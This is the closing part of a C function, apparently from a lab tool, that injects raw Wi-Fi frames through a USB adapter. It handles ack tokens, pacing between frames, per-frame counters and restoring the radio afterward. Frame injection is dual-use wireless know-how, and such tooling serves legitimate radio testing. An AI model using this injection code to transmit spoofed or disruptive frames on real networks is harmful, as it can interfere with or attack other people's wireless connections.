      result = LIBUSB_ERROR_INVALID_PARAM;
      break;
    }
    if (!len) { result = LIBUSB_ERROR_INVALID_PARAM; break; }
    bool wantToken = cfg->ack && !(frame[4] & 1) && (frame[0] & 0x0c) != 0x04;
    uint8_t token = wantToken ? (uint8_t)(((i % 63) + 1) << 2) : 0;
    int rc = injectionExchange(usb, frame, len, channel, width, cfg->rate, token);
    if (!labAccountExchange(rc, token != 0, interrupted != 0, &counters, &result))
      break;
    if (cfg->intervalMs && (!cfg->count || i + 1 < cfg->count) && !interrupted) {
      struct timespec remaining = {.tv_sec=(time_t)(cfg->intervalMs / 1000),
                                   .tv_nsec=(long)(cfg->intervalMs % 1000) * 1000000L};
      while (nanosleep(&remaining, &remaining)) {
        if (interrupted || errno != EINTR) break;
      }
    }
  }
  result = afterCleanup(result, writeReg(usb, 0x522, 1, 0xff));
  printf("%s summary: requested=%u sent=%u acked=%u no_ack=%u channel=%u width=%u rate=%u\n",
         names[cfg->kind], cfg->count, counters.sent, counters.acked, counters.noAck,
         channel, width, cfg->rate);
  // Ctrl-C with a clean radio restore remains exit 0; cleanup failures propagate.
  if (result == SESSION_CLEANUP_FAILED)
    fputs("lab: radio cleanup failed; radio state is unconfirmed\n", stderr);
  return result;
}

#endif // T2U_LAB_RADIO && !T2U_LAB_RADIO_H
